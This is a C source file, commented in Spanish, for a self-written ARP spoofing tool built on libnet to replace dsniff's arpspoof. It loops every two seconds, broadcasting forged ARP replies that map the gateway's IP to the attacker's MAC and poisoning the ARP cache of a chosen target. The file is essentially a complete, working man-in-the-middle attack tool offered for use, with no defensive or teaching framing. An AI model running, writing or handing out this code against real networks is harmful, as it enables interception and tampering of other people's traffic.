/* arpspoof propio (sustituye dsniff/arpspoof muerto): envenena ARP entre
 * objetivo y puerta de enlace usando libnet. Uso:
 *   arpspoof -i <iface> -t <ip-objetivo> <ip-puerta>
 * Imprime "[ERROR] ..." en fallos (formato que parsea el handler). */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <libnet.h>
static volatile sig_atomic_t stop = 0;
static void on_sig(int s){(void)s;stop=1;}
int main(int argc,char**argv){
  const char *iface=NULL,*target=NULL,*gw=NULL; int c;
  while((c=getopt(argc,argv,"i:t:"))!=-1){
    if(c=='i')iface=optarg; else if(c=='t')target=optarg;
  }
  if(optind<argc)gw=argv[optind];
  if(!iface||!target||!gw){fprintf(stderr,"[ERROR] uso: arpspoof -i iface -t objetivo puerta\n");return 1;}
  char err[LIBNET_ERRBUF_SIZE];
  libnet_t *l=libnet_init(LIBNET_LINK,iface,err);
  if(!l){fprintf(stderr,"[ERROR] libnet_init: %s\n",err);return 1;}
  struct libnet_ether_addr *my=libnet_get_hwaddr(l);
  uint32_t tip=libnet_name2addr4(l,(char*)target,LIBNET_DONT_RESOLVE);
  uint32_t gip=libnet_name2addr4(l,(char*)gw,LIBNET_DONT_RESOLVE);
  if(!my||tip==(uint32_t)-1||gip==(uint32_t)-1){fprintf(stderr,"[ERROR] direcciones invalidas\n");return 1;}
  signal(SIGINT,on_sig);signal(SIGTERM,on_sig);
  uint8_t bcast[6]={0xff,0xff,0xff,0xff,0xff,0xff};
  while(!stop){
    /* respuesta ARP falsa: la puerta esta en mi MAC (broadcast, simple) */
    libnet_ptag_t t=libnet_build_arp(ARPHRD_ETHER,ETHERTYPE_IP,6,4,ARPOP_REPLY,
      my->ether_addr_octet,(uint8_t*)&gip,bcast,(uint8_t*)&tip,NULL,0,l,0);
    if(t!=-1){
      libnet_build_ethernet(bcast,my->ether_addr_octet,ETHERTYPE_ARP,NULL,0,l,0);
      libnet_write(l);
    }
    libnet_clear_packet(l);
    sleep(2);
  }
  libnet_destroy(l);
  return 0;
}
